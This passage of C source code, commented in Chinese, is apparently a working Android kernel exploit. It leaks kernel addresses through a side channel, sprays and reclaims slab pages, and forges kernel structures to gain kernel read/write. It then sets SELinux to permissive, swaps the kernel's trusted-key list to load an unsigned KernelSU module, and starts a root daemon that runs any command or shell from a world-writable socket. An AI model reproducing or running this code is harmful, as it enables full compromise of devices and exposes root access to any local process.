      uint64_t next = (i + 1 < nb) ? (uint64_t)(payload_base + POL_NODE_OFF + (uintptr_t)((i + 1) * 64)) : 0;
      memcpy(np + 0, &next, 8);
      uint32_t sb = bases[i];
      memcpy(np + 0x38, &sb, 4);
    }
    for (int t = 0; t < 2; t++) {
      uint32_t b0 = (types[t] / 384) * 384;
      int idx = 0; for (int i = 0; i < nb; i++) if (bases[i] == b0) idx = i;
      uint32_t bit = types[t] - b0;
      uint32_t word = bit / 64, bo = bit % 64;
      uint64_t cur = 0;
      memcpy(&cur, nodes + idx * 64 + 8 + word * 8, 8);
      cur |= (1ULL << bo);
      memcpy(nodes + idx * 64 + 8 + word * 8, &cur, 8);
    }
    hi = 0;
    for (int t = 0; t < 2; t++) if (types[t] + 1 > hi) hi = types[t] + 1;
    size_t wlen = (size_t)nb * 64;
    if (noh_kwrite(g_rwfd, payload_base + POL_NODE_OFF, nodes, wlen) != (ssize_t)wlen) {
      snprintf(msg, cap, "NOH_SELINUX_FAIL write_keep_nodes");
      return -1;
    }
  }
  uint64_t want_node = node_ptr;
  ssize_t w1 = noh_kwrite(g_rwfd, pn_addr, &want_node, 8);
  ssize_t w2 = noh_kwrite(g_rwfd, ph_addr, &hi, 4);
  uint64_t got_node = 0; uint32_t got_hi = 0;
  noh_kread(g_rwfd, pn_addr, &got_node, 8);
  noh_kread(g_rwfd, ph_addr, &got_hi, 4);
  if (w1 != 8 || w2 != 4 || got_node != want_node || got_hi != hi) {
    snprintf(msg, cap, "NOH_SELINUX_FAIL map write=%zd/%zd node=%016llx hi=%u",
             w1, w2, (unsigned long long)got_node, got_hi);
    return -1;
  }
  return 0;
}

static int noh_selinux_set_effective(int permissive, char *msg, size_t cap) {
  if (g_rwfd < 0 || !g_text || !payload_base) {
    snprintf(msg, cap, "NOH_SELINUX_FAIL no_krw");
    return -1;
  }
  if (!permissive) {
    if (noh_selinux_resolve_keep_types() != 0) {
      snprintf(msg, cap, "NOH_SELINUX_FAIL resolve_types");
      return -1;
    }
    noh_selinux_collect_keep_sids();
  }
  int nodes = 0, patched = 0, bad = 0, ar = 0;
  if (noh_selinux_write_map(permissive, msg, cap) != 0) return -1;
  /* 只在关闭全 permissive 时做第二遍：第一遍后等待 100ms，清掉切换瞬间并发计算遗留的
   * AVD_FLAGS_PERMISSIVE 节点（shell/App 控制域的条目会按 keep_sid 保留 bit0）。 */
  for (int pass = 0; pass < (permissive ? 1 : 2); pass++) {
    int n2 = 0, p2 = 0, b2 = 0;
    ar = noh_selinux_patch_avc(permissive, &n2, &p2, &b2);
    nodes = n2; patched += p2; bad += b2;
    if (!permissive && pass == 0) usleep(100000);
  }
  g_selinux_perm_armed = permissive ? 1 : 0;
  noh_selinux_write_state_file();
  if (ar != 0 || bad != 0) {
    snprintf(msg, cap, "NOH_SELINUX_PARTIAL mode=%s avc_nodes=%d patched=%d bad=%d keep_sids=%d",
             permissive ? "Permissive" : "Enforcing", nodes, patched, bad, g_selinux_keep_sid_n);
    return -1;
  }
  snprintf(msg, cap, "NOH_SELINUX_OK mode=%s avc_nodes=%d patched=%d keep_sids=%d",
           permissive ? "Permissive" : "Enforcing", nodes, patched, g_selinux_keep_sid_n);
  return 0;
}



/* ===================== 日志（裸 fd，便于挪到高位避免被 dup2 覆盖） ===================== */

/* ===================== v18：可选 KernelSU LKM 加载 =====================
 * 仅当环境变量 NOH_KSU=1 时执行（默认不启用，保持 Magisk 方案原样）。
 * 步骤：
 *   1) keyctl(JOIN_SESSION_KEYRING, "noh_ksu_ring") + add_key("asymmetric", cert)
 *   2) kread cred->session_keyring（cred+0x58）拿到我们的密钥环指针
 *   3) kread 原 builtin_trusted_keys，kwrite 指向我们的会话密钥环
 *   4) syscall(init_module, ko, len, "") 加载已签名模块（MODULE_SIG_FORCE 绕过）
 *   5) 还原 builtin_trusted_keys
 */
static unsigned char *ksu_read_file(const char *path, size_t *out_len) {
  int fd = open(path, O_RDONLY | O_CLOEXEC);
  if (fd < 0) return NULL;
  struct stat st;
  if (fstat(fd, &st) != 0 || st.st_size <= 0 || st.st_size > (64 * 1024 * 1024)) { close(fd); return NULL; }
  size_t sz = (size_t)st.st_size;
  unsigned char *buf = (unsigned char *)malloc(sz);
  if (!buf) { close(fd); return NULL; }
  size_t got = 0;
  while (got < sz) {
    ssize_t n = read(fd, buf + got, sz - got);
    if (n <= 0) break;
    got += (size_t)n;
  }
  close(fd);
  if (got != sz) { free(buf); return NULL; }
  *out_len = sz;
  return buf;
}

static void ksu_try_load_module(int hfd, uint64_t taskp) {
  if (!getenv("NOH_KSU")) return;
  const char *kop = getenv("NOH_KSU_KO");   if (!kop || !*kop) kop = "/data/local/tmp/kernelsu_noh.ko";
  const char *cap = getenv("NOH_KSU_CERT"); if (!cap || !*cap) cap = "/data/local/tmp/kernelsu_noh_cert.der";
  size_t clen = 0, klen = 0;
  unsigned char *cert = ksu_read_file(cap, &clen);
  if (!cert) { LOG("[-] ksu: read cert '%s' failed errno=%d", cap, errno); return; }
  unsigned char *ko = ksu_read_file(kop, &klen);
  if (!ko) { LOG("[-] ksu: read ko '%s' failed errno=%d", kop, errno); free(cert); return; }
  LOG("[*] ksu: cert=%zu bytes ko=%zu bytes", clen, klen);

  errno = 0;
  long jr = syscall(__NR_keyctl, (unsigned long)KEYCTL_JOIN_SESSION_KEYRING, (unsigned long)"noh_ksu_ring", 0UL, 0UL, 0UL);
  LOG("[*] ksu: join_session_keyring -> %ld errno=%d", jr, errno);
  errno = 0;
  long ak = syscall(__NR_add_key, "asymmetric", NULL, cert, clen, (long)KEY_SPEC_SESSION_KEYRING);
  LOG("[*] ksu: add_key(asymmetric) -> %ld errno=%d", ak, errno);
  free(cert);

  uint64_t credp = 0, keyring = 0;
  if (noh_kread(hfd, (uintptr_t)(taskp + 0x978), &credp, 8) != 8 || credp < 0xffffff8000000000ULL) {
    LOG("[-] ksu: read task->cred failed credp=%016llx", (unsigned long long)credp);
    free(ko); return;
  }
  if (noh_kread(hfd, (uintptr_t)(credp + 0x58), &keyring, 8) != 8 || keyring < 0xffffff8000000000ULL) {
    LOG("[-] ksu: read cred->session_keyring failed credp=%016llx kr=%016llx", (unsigned long long)credp, (unsigned long long)keyring);
    free(ko); return;
  }
  LOG("[*] ksu: task=%016llx cred=%016llx session_keyring=%016llx",
      (unsigned long long)taskp, (unsigned long long)credp, (unsigned long long)keyring);

  uintptr_t btk = (uintptr_t)(g_text + OFF_BUILTIN_TRUSTED_KEYS);
  uint64_t orig = 0;
  if (noh_kread(hfd, btk, &orig, 8) != 8) {
    LOG("[-] ksu: kread builtin_trusted_keys failed errno=%d", errno);
    free(ko); return;
  }
  LOG("[*] ksu: builtin_trusted_keys orig=%016llx", (unsigned long long)orig);
  if (noh_kwrite(hfd, btk, &keyring, 8) != 8) {
    LOG("[-] ksu: kwrite builtin_trusted_keys failed errno=%d", errno);
    free(ko); return;
  }
  uint64_t chk = 0;
  noh_kread(hfd, btk, &chk, 8);
  LOG("[*] ksu: builtin_trusted_keys <- %016llx readback=%016llx %s",
      (unsigned long long)keyring, (unsigned long long)chk, chk == keyring ? "SWAPPED" : "SWAP_FAIL");

  errno = 0;
  long im = syscall(__NR_init_module, ko, klen, "");
  int ime = errno;
  LOG("[*] ksu: init_module ret=%ld errno=%d", im, ime);
  free(ko);

  if (noh_kwrite(hfd, btk, &orig, 8) == 8) {
    uint64_t rb = 0;
    noh_kread(hfd, btk, &rb, 8);
    LOG("[*] ksu: builtin_trusted_keys restore=%016llx readback=%016llx %s",
        (unsigned long long)orig, (unsigned long long)rb, rb == orig ? "RESTORED" : "RESTORE_FAIL");
  } else {
    LOG("[-] ksu: restore builtin_trusted_keys kwrite failed errno=%d", errno);
  }

  /* /proc/modules 确认 */
  int mfd = open("/proc/modules", O_RDONLY | O_CLOEXEC);
  if (mfd >= 0) {
    char mb[4096];
    ssize_t mn = read(mfd, mb, sizeof(mb) - 1);
    close(mfd);
    if (mn > 0) {
      mb[mn] = 0;
      char *ml = strstr(mb, "kernelsu_noh ");
      if (ml) {
        char *me = strchr(ml, '\n'); if (me) *me = 0;
        LOG("[*] ksu: /proc/modules: %s", ml);
      } else {
        LOG("[-] ksu: /proc/modules has no kernelsu_noh");
      }
    }
  }
  if (im == 0) LOG("[+] NOH_KSU_LOADED module=kernelsu_noh");
  else LOG("[-] NOH_KSU_LOAD_FAIL ret=%ld errno=%d", im, ime);
}

static int g_logfd = -1;

static long long now_ms(void) {
  struct timespec ts;
  clock_gettime(CLOCK_MONOTONIC, &ts);
  return (long long)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}
static long long g_t0_ms;

static void LOG(const char *fmt, ...) {
  char buf[1024], out[1200];
  va_list ap;
  long long el;
  int n;
  va_start(ap, fmt);
  vsnprintf(buf, sizeof(buf), fmt, ap);
  va_end(ap);
  el = now_ms() - g_t0_ms;
  n = snprintf(out, sizeof(out), "[%6lld.%03lld] %s\n", el / 1000, el % 1000, buf);
  if (n > 0) {
    ssize_t w = write(1, out, (size_t)n);
    (void)w;
    if (g_logfd >= 0) {
      w = write(g_logfd, out, (size_t)n);
      fsync(g_logfd);
    }
  }
}

static void log_mm_slabinfo(const char *stage) {
  if (!getenv("STAGE34_SLUB_DIAG")) return;
  int fd = open("/proc/slabinfo", O_RDONLY | O_CLOEXEC);
  if (fd < 0) { LOG("[-] slabinfo %s: open errno=%d", stage, errno); return; }
  static char buf[65536];
  ssize_t n = 0;
  for (;;) {
    ssize_t r = read(fd, buf + n, sizeof(buf) - 1 - (size_t)n);
    if (r <= 0) break;
    n += r;
    if ((size_t)n >= sizeof(buf) - 1) break;
  }
  close(fd);
  if (n <= 0) { LOG("[-] slabinfo %s: read errno=%d", stage, errno); return; }
  buf[n] = 0;
  char *line = strstr(buf, "mm_struct ");
  if (line) {
    char *e = strchr(line, '\n');
    if (e) *e = 0;
    LOG("[*] slabinfo %s: %s", stage, line);
  } else {
    LOG("[-] slabinfo %s: no mm_struct line", stage);
  }
}


/* ===================== 阶段 6 v15：root 命令服务（UNIX socket，daemon 子进程） ===================== */
#define ROOT_SOCK_PATH "/data/local/tmp/noh_root.sock"

static void root_daemon_main(void) {
  /* 运行在 stage5 主进程 fork 出的子进程里：uid=0、caps 满、SELinux permissive、
   * pid 已由 copy_process→hkip_init_task 通过 hvc 登记进 HKIP 位图。 */
  /* 脱离 App/zygote 的进程组与会话：即使 App 被系统杀掉/重启 zygote，命令服务仍存活；
   * 忽略 SIGPIPE，避免客户端中途断开（如 zygote 重启杀掉 App）时守护进程被信号终止。 */
  signal(SIGPIPE, SIG_IGN);
  (void)setsid();
  /* 保留 stage5 继承到的完整 Android 环境变量（ANDROID_ROOT/ANDROID_DATA/
   * BOOTCLASSPATH/DEX2OATBOOTCLASSPATH 等）：LSPosed 的 lspd 通过 app_process
   * 启动，缺少这些变量时会静默退出（实测 ./lspd --force 立即返回 0、不创建
   * /data/adb/lspd）；同时补上命令服务需要的 PATH/HOME。 */
  setenv("PATH", "/system/bin:/system/xbin:/vendor/bin:/sbin:/product/bin:/data/local/tmp", 1);
  setenv("HOME", "/data/local/tmp", 1);
  noh_selinux_write_state_file();
  unlink(ROOT_SOCK_PATH);
  int srv = socket(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0);
  if (srv < 0) _exit(120);
  struct sockaddr_un sa;
  memset(&sa, 0, sizeof(sa));
  sa.sun_family = AF_UNIX;
  snprintf(sa.sun_path, sizeof(sa.sun_path), "%s", ROOT_SOCK_PATH);
  if (bind(srv, (struct sockaddr *)&sa, sizeof(sa)) != 0) _exit(121);
  chmod(ROOT_SOCK_PATH, 0666);
  if (listen(srv, 16) != 0) _exit(122);
  for (;;) {
    int c = accept4(srv, NULL, NULL, SOCK_CLOEXEC);
    if (c < 0) { usleep(20000); continue; }
    char cmd[8192];
    size_t n = 0;
    for (;;) {
      if (n + 1 >= sizeof(cmd)) break;
      char ch;
      ssize_t r = read(c, &ch, 1);
      if (r <= 0) break;
      if (ch == '\n') break;
      cmd[n++] = ch;
    }
    cmd[n] = 0;
    while (n > 0 && (cmd[n - 1] == '\n' || cmd[n - 1] == '\r')) cmd[--n] = 0;
    if (n == 0) { close(c); continue; }
    if (strncmp(cmd, "__NOH_SELINUX_", 14) == 0) {
      char sout[512];
      if (strcmp(cmd, "__NOH_SELINUX_STATE__") == 0) {
        snprintf(sout, sizeof(sout), "NOH_SELINUX_STATE=%s\n__RC=0__\n",
                 g_selinux_perm_armed ? "PERMISSIVE" : "ENFORCING");
      } else if (strncmp(cmd, "__NOH_SELINUX_SET__", 19) == 0) {
        int target = atoi(cmd + 19);
        char smsg[384];
        int sr = noh_selinux_set_effective(target ? 1 : 0, smsg, sizeof(smsg));
        snprintf(sout, sizeof(sout), "%s\n__RC=%d__\n", smsg, sr == 0 ? 0 : 1);
      } else {
        snprintf(sout, sizeof(sout), "NOH_SELINUX_UNKNOWN\n__RC=2__\n");
      }
      ssize_t sw = write(c, sout, strlen(sout)); (void)sw;
      close(c);
      continue;
    }
    if (strcmp(cmd, "!SHELL") == 0) {
      /* Magisk-style interactive su shell: run /system/bin/sh with the socket as stdio */
      pid_t sp = fork();
      if (sp == 0) {
        dup2(c, 0); dup2(c, 1); dup2(c, 2);
        if (c > 2) close(c);
        close(srv);
        char *const av[] = {"/system/bin/sh", NULL};
        setenv("TERM", "xterm", 1);
        extern char **environ;
        execve("/system/bin/sh", av, environ);
        _exit(127);
      }
      if (sp > 0) { int st = 0; waitpid(sp, &st, 0); }
      close(c);
      continue;
    }
    pid_t p = fork();
    if (p == 0) {
      dup2(c, 0); dup2(c, 1); dup2(c, 2);
      if (c > 2) close(c);
      close(srv);
      char *const av[] = {"/system/bin/sh", "-c", cmd, NULL};
      extern char **environ;
      execve("/system/bin/sh", av, environ);
      _exit(127);
    }
    if (p > 0) {
      int st = 0;
      waitpid(p, &st, 0);
      int rc = WIFEXITED(st) ? WEXITSTATUS(st) : (WIFSIGNALED(st) ? 128 + WTERMSIG(st) : 127);
      char tail[64];
      int tl = snprintf(tail, sizeof(tail), "\n__RC=%d__\n", rc);
      ssize_t w = write(c, tail, (size_t)tl); (void)w;
    } else {
      const char *msg = "fork failed\n__RC=127__\n";
      ssize_t w = write(c, msg, strlen(msg)); (void)w;
    }
    close(c);
  }
}

static void put64(unsigned char *p, size_t off, uint64_t v) { memcpy(p + off, &v, 8); }
static void put32(unsigned char *p, size_t off, uint32_t v) { memcpy(p + off, &v, 4); }

/* ===================== 泄漏出来的地址 / payload 地址 ===================== */
static uintptr_t page_base;
static uintptr_t fake_fops;
static uintptr_t fake_lock;
static uintptr_t fake_w0;
static uintptr_t fake_task;
static uintptr_t binwrite_target;

static unsigned char *skb_buf;

/* ===================== 子进程/memfd 工具 ===================== */
static _Atomic int g_clone_fail, g_clone_ok;

static pid_t clone_child(void) {
  pid_t child = (pid_t)syscall(SYS_clone, (unsigned long)SIGCHLD, 0, 0, 0, 0);
  if (child < 0) { atomic_fetch_add(&g_clone_fail, 1); if (atomic_load(&g_clone_fail) <= 3) LOG("[-] clone failed errno=%d", errno); }
  else atomic_fetch_add(&g_clone_ok, 1);
  if (child == 0) {
    prctl(PR_SET_PDEATHSIG, SIGKILL);
    if (getppid() == 1) _exit(0);
    pin_to_core(0);
    for (;;) pause();
  }
  return child;
}

static pid_t clone_leak_child(struct kernelsnitch_shared_state *ks) {
  pid_t child = (pid_t)syscall(SYS_clone, (unsigned long)SIGCHLD, 0, 0, 0, 0);
  if (child == 0) {
    kernelsnitch_find_collisions(ks);
    _exit(0);
  }
  return child;
}

static int open_memfd(pid_t child) {
  char path[64];
  snprintf(path, sizeof(path), "/proc/%d/mem", child);
  return open(path, O_RDONLY | O_CLOEXEC);
}

static void kill_child(pid_t child) {
  if (child <= 0) return;
  kill(child, SIGKILL);
  waitpid(child, NULL, 0);
}

struct mm_ctx {
  size_t mm_cnt;
  pid_t *childs;
  int *memfds;
};

static struct mm_ctx prepare_ctx, spray_ctx, pre_ctx, post_ctx;
static pid_t child_leak;
static int memfd_leak = -1;
static size_t mm_objs_per_slab;

/* ===================== 回收 socket ===================== */
static int reclaim_sv[SKB_RECLAIM_PAIRS][2];
static int order3_hold_sv[ORDER3_HOLD_PAIRS_MAX][2];
static int order3_hold_pairs;
static int order3_hold_inited;

static void order3_hold_end(void) {
  if (!order3_hold_inited) return;
  for (int p = 0; p < order3_hold_pairs; p++) {
    for (int i = 0; i < 2; i++) {
      if (order3_hold_sv[p][i] >= 0) {
        close(order3_hold_sv[p][i]);
        order3_hold_sv[p][i] = -1;
      }
    }
  }
  order3_hold_pairs = 0;
}

static long env_long(const char *name, long defv) {
  const char *e = getenv(name);
  if (!e || !*e) return defv;
  return strtol(e, NULL, 0);
}

static void order3_hold_begin(const struct msghdr *msg) {
  long max_pages = env_long("STAGE34_ABSORB_PAGES", 8192);
  long pages = 0;
  int skbs = 0;
  if (!order3_hold_inited) {
    for (int p = 0; p < ORDER3_HOLD_PAIRS_MAX; p++) {
      order3_hold_sv[p][0] = -1;
      order3_hold_sv[p][1] = -1;
    }
    order3_hold_inited = 1;
  }
  while (order3_hold_pairs < ORDER3_HOLD_PAIRS_MAX && pages < max_pages) {
    int p = order3_hold_pairs;
    if (socketpair(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0, order3_hold_sv[p]) != 0)
      break;
    order3_hold_pairs++;
    int sent = 0;
    for (int i = 0; i < 3; i++) {
      if (sendmsg(order3_hold_sv[p][0], msg, MSG_DONTWAIT) <= 0) break;
      sent++;
    }
    if (!sent) {
      close(order3_hold_sv[p][0]);
      close(order3_hold_sv[p][1]);
      order3_hold_sv[p][0] = -1;
      order3_hold_sv[p][1] = -1;
      order3_hold_pairs--;
      break;
    }
    skbs += sent;
    pages += (long)sent * 2;
  }
  LOG("[*] order3 absorb: pairs=%d skbs=%d pages=%ld", order3_hold_pairs, skbs, pages);
}

/* ---- payload 页里的常值哨兵 ---- */
#define CANARY_PARENT_L 0x4545454545454545ULL  /* fake_fops+0x10: 被读来比较，不能等于栈地址 */
#define CANARY_PARENT_PC 0x4343434343434343ULL
#define CANARY_PARENT_R 0x4444444444444444ULL  /* fake_fops+0x08: 写完后变成 target */
#define CANARY_SCRATCH  0x5351525351525351ULL

static void build_payload(uintptr_t base) {
  payload_base = base + (uintptr_t)SKB_DATA_DELTA;
  fake_fops = payload_base + FOPS_OFF;
  fake_lock = payload_base + LOCK_OFF;
  fake_w0 = payload_base + W0_OFF;
  fake_task = payload_base + FAKE_TASK_OFF;
  binwrite_target = g_text + OFF_ASHMEM_MISC_FOPS;

  memset(skb_buf, 0, SKB_SEND_SIZE);
  for (size_t chunk = 0; chunk < SKB_SEND_SIZE; chunk += ORDER3_SIZE) {
    unsigned char *p = skb_buf + chunk;

    /* ---- fake rt_mutex ---- */
    put32(p, LOCK_OFF + 0x00, 0);                     /* raw_lock = unlocked */
    put32(p, LOCK_OFF + 0x04, SPINLOCK_MAGIC);
    put32(p, LOCK_OFF + 0x08, 0xffffffffU);           /* owner_cpu = -1 */
    put32(p, LOCK_OFF + 0x0c, 0);
    put64(p, LOCK_OFF + 0x10, SPINLOCK_OWNER_INIT);   /* spinlock owner = -1 */
    put64(p, LOCK_OFF + RTM_WAITERS_NODE, fake_w0);
    put64(p, LOCK_OFF + RTM_WAITERS_LEFT, fake_w0);
    put64(p, LOCK_OFF + RTM_OWNER, fake_task | 1);

    /* ---- fake_w0: lock 的 top waiter ---- */
    put64(p, W0_OFF + WTR_TREE_PC, 1);                /* 黑根 */
    put64(p, W0_OFF + WTR_TREE_RIGHT, 0);
    put64(p, W0_OFF + WTR_TREE_LEFT, 0);
    put64(p, W0_OFF + WTR_PI_TREE_PC, 0);
    put64(p, W0_OFF + 0x20, 0);
    put64(p, W0_OFF + 0x28, 0);
    put64(p, W0_OFF + WTR_TASK, fake_task);
    put64(p, W0_OFF + WTR_LOCK, fake_lock);           /* BUG_ON(top_waiter->lock != lock) 用 */
    put32(p, W0_OFF + WTR_PRIO, FAKE_W0_PRIO);
    put32(p, W0_OFF + WTR_PRIO + 4, 0);
    put64(p, W0_OFF + WTR_DEADLINE, 0);

    /* ---- fake task_struct ---- */
    put32(p, FAKE_TASK_OFF + TS_USAGE_OFF, 0x100);
    put32(p, FAKE_TASK_OFF + TS_PRIO_OFF, FAKE_TASK_PRIO_X);
    put32(p, FAKE_TASK_OFF + TS_PI_LOCK_OFF + 0x00, 0);
    put32(p, FAKE_TASK_OFF + TS_PI_LOCK_OFF + 0x04, SPINLOCK_MAGIC);
    put32(p, FAKE_TASK_OFF + TS_PI_LOCK_OFF + 0x08, 0xffffffffU);
    put32(p, FAKE_TASK_OFF + TS_PI_LOCK_OFF + 0x0c, 0);
    put64(p, FAKE_TASK_OFF + TS_PI_LOCK_OFF + 0x10, SPINLOCK_OWNER_INIT);
    put64(p, FAKE_TASK_OFF + TS_PI_WAITERS_OFF, 0);
    put64(p, FAKE_TASK_OFF + TS_PI_LEFTMOST_OFF, 0);
    put64(p, FAKE_TASK_OFF + TS_PI_TOP_TASK_OFF, 0);
    put64(p, FAKE_TASK_OFF + TS_PI_BLOCKED_ON_OFF, 0);

    /* ---- fake_fops：既是 rb_erase 的 parent 节点，也是真 file_operations ---- */
    put64(p, FOPS_OFF + 0x00, 0);                                        /* owner */
    put64(p, FOPS_OFF + 0x08, 0);                                        /* llseek（随后被 rb_erase 改写成 target） */
    put64(p, FOPS_OFF + 0x10, g_text + OFF_CONFIGFS_READ_FILE);          /* read */
    put64(p, FOPS_OFF + 0x18, g_text + OFF_CONFIGFS_WRITE_BIN);          /* write */
    put64(p, FOPS_OFF + 0x48, g_text + OFF_ASHMEM_IOCTL);                /* unlocked_ioctl */
    put64(p, FOPS_OFF + 0x58, g_text + OFF_ASHMEM_MMAP);                 /* mmap */
    /* 4.14 file_operations 没有 mmap_supported_flags：open=0x60, flush=0x68, release=0x70
     * （已由 misc_open 0xad5850 [f_op+0x60]、____fput 0x3c4d78 [f_op+0x70]、filp_close [f_op+0x68] 反汇编核对） */
    put64(p, FOPS_OFF + 0x60, g_text + OFF_ASHMEM_OPEN);                 /* open */
    put64(p, FOPS_OFF + 0x70, g_text + OFF_ASHMEM_RELEASE);              /* release */

    /* ---- 写目标槽 ---- */
    put64(p, SCRATCH_OFF, CANARY_SCRATCH);
  }
}

/* ===================== 页回收（mm_struct slab → skb 分片页） ===================== */
static int prepare_kernel_page(void) {
  mm_objs_per_slab = ORDER3_SIZE / MM_SZ_414; /* 34 */
  LOG("[*] prepare_kernel_page: mm_objs_per_slab=%zu", mm_objs_per_slab);

  prepare_ctx.mm_cnt = 32 * mm_objs_per_slab;
  prepare_ctx.childs = calloc(prepare_ctx.mm_cnt, sizeof(pid_t));
  prepare_ctx.memfds = calloc(prepare_ctx.mm_cnt, sizeof(int));

  spray_ctx.mm_cnt = (1 + 5) * mm_objs_per_slab;
  spray_ctx.childs = calloc(spray_ctx.mm_cnt, sizeof(pid_t));
  spray_ctx.memfds = calloc(spray_ctx.mm_cnt, sizeof(int));

  pre_ctx.mm_cnt = mm_objs_per_slab - 1;
  pre_ctx.childs = calloc(pre_ctx.mm_cnt, sizeof(pid_t));
  pre_ctx.memfds = calloc(pre_ctx.mm_cnt, sizeof(int));

  post_ctx.mm_cnt = mm_objs_per_slab;
  post_ctx.childs = calloc(post_ctx.mm_cnt, sizeof(pid_t));
  post_ctx.memfds = calloc(post_ctx.mm_cnt, sizeof(int));

  pin_to_core(0);
  for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) prepare_ctx.childs[i] = clone_child();
  /* 立即打开 /proc/<pid>/mem 把 mm_struct 钉住（否则 kill 子进程时 mm 就被释放了） */
  for (size_t i = 0; i < prepare_ctx.mm_cnt; i++)
    prepare_ctx.memfds[i] = open_memfd(prepare_ctx.childs[i]);
  for (size_t i = 0; i < spray_ctx.mm_cnt; i++) {
    spray_ctx.childs[i] = clone_child();
    spray_ctx.memfds[i] = open_memfd(spray_ctx.childs[i]);
  }
  LOG("[*] cloned prepare=%zu spray=%zu (memfds pinned)", prepare_ctx.mm_cnt, spray_ctx.mm_cnt);

  int ncpu = (int)sysconf(_SC_NPROCESSORS_ONLN);
  struct kernelsnitch_shared_state *ks =
      kernelsnitch_setup(MM_SZ_414, MM_ORDER_414, ncpu, KSNITCH_COLLISIONS, 0, 0);

  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) pre_ctx.childs[i] = clone_child();
  child_leak = clone_leak_child(ks);
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) post_ctx.childs[i] = clone_child();
  LOG("[*] cloned pre=%zu leak=%d post=%zu (clone ok=%d fail=%d)", pre_ctx.mm_cnt, (int)child_leak, post_ctx.mm_cnt, atomic_load(&g_clone_ok), atomic_load(&g_clone_fail));

  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) pre_ctx.memfds[i] = open_memfd(pre_ctx.childs[i]);
  memfd_leak = open_memfd(child_leak);
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) post_ctx.memfds[i] = open_memfd(post_ctx.childs[i]);
  if (memfd_leak < 0) { LOG("[-] open /proc/%d/mem failed errno=%d", (int)child_leak, errno); return 0; }
  {
    int bad = 0;
    for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) if (prepare_ctx.memfds[i] < 0) bad++;
    LOG("[*] memfd check prepare: bad=%d", bad);
    bad = 0;
    for (size_t i = 0; i < spray_ctx.mm_cnt; i++) if (spray_ctx.memfds[i] < 0) bad++;
    LOG("[*] memfd check spray: bad=%d", bad);
    bad = 0;
    for (size_t i = 0; i < pre_ctx.mm_cnt; i++) if (pre_ctx.memfds[i] < 0) bad++;
    LOG("[*] memfd check pre: bad=%d", bad);
    bad = 0;
    for (size_t i = 0; i < post_ctx.mm_cnt; i++) if (post_ctx.memfds[i] < 0) bad++;
    LOG("[*] memfd check post: bad=%d", bad);
  }

  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) kill_child(pre_ctx.childs[i]);
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) kill_child(post_ctx.childs[i]);
  for (size_t i = 0; i < spray_ctx.mm_cnt; i++) kill_child(spray_ctx.childs[i]);
  for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) {
    kill_child(prepare_ctx.childs[i]);
    prepare_ctx.childs[i] = -1;
  }
  waitpid(child_leak, NULL, 0);
  LOG("[*] children killed, memfds pinned: pre=%zu leak=1 post=%zu", pre_ctx.mm_cnt, post_ctx.mm_cnt);

  if (!kernelsnitch_found_collisions(ks)) {
    LOG("[-] KernelSnitch collision finding failed state=%d", ks->state);
    return 0;
  }
  LOG("[*] collisions found (%zu), bruteforcing...", ks->collisions);
  kernelsnitch_bruteforce(ks);
  uintptr_t leaked = (uintptr_t)ks->mm_struct;
  if (leaked == (uintptr_t)-1 || !leaked) {
    LOG("[-] KernelSnitch mm_struct leak failed");
    return 0;
  }
  page_base = leaked & ~(uintptr_t)(ORDER3_SIZE - 1);
  LOG("[+] leaked mm_struct=%016zx base=%016zx obj=%zu",
      (size_t)leaked, (size_t)page_base, (size_t)((leaked - page_base) / MM_SZ_414));

  build_payload(page_base);
  LOG("[*] payload_base=%016zx fake_lock=%016zx fake_w0=%016zx fake_task=%016zx fake_fops=%016zx target=%016zx",
      (size_t)payload_base, (size_t)fake_lock, (size_t)fake_w0, (size_t)fake_task,
      (size_t)fake_fops, (size_t)binwrite_target);

  /* ---- 准备回收 socket ---- */
  int sndbuf = 1 << 20;
  for (int p = 0; p < SKB_RECLAIM_PAIRS; p++) {
    if (socketpair(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0, reclaim_sv[p]) != 0) {
      LOG("[-] reclaim socketpair failed errno=%d", errno);
      return 0;
    }
    setsockopt(reclaim_sv[p][0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
    int fl = fcntl(reclaim_sv[p][1], F_GETFL, 0);
    if (fl >= 0) fcntl(reclaim_sv[p][1], F_SETFL, fl | O_NONBLOCK);
  }
  int pcp_shaping_sv[2];
  if (socketpair(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0, pcp_shaping_sv) != 0) {
    LOG("[-] pcp shaping socketpair failed errno=%d", errno);
    return 0;
  }

  struct iovec iov;
  memset(&iov, 0, sizeof(iov));
  iov.iov_base = skb_buf;
  iov.iov_len = SKB_SEND_SIZE;
  struct msghdr msg;
  memset(&msg, 0, sizeof(msg));
  msg.msg_iov = &iov;
  msg.msg_iovlen = 1;

  if (sendmsg(pcp_shaping_sv[0], &msg, 0) <= 0)
    LOG("[-] pcp shaping sendmsg failed errno=%d", errno);

  pin_to_core(0);
  sched_yield(); sched_yield(); sched_yield(); sched_yield();

  /* ---- 释放 leak slab 的其它对象 ---- */
  log_mm_slabinfo("A:before-any-close");
  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) { close(pre_ctx.memfds[i]); pre_ctx.memfds[i] = -1; }
  log_mm_slabinfo("B:after-pre-close");
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) { close(post_ctx.memfds[i]); post_ctx.memfds[i] = -1; }
  log_mm_slabinfo("C:after-post-close");
  for (size_t i = 0; i < spray_ctx.mm_cnt; i += mm_objs_per_slab) {
    close(spray_ctx.memfds[i]); spray_ctx.memfds[i] = -1;
  }
  close(pcp_shaping_sv[0]);
  close(pcp_shaping_sv[1]);
  log_mm_slabinfo("D:after-spray-close");

  /* ---- order-0 预填充 ---- */
  {
    size_t len = 16UL << 20;
    unsigned char *p = mmap(NULL, len, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (p != MAP_FAILED) {
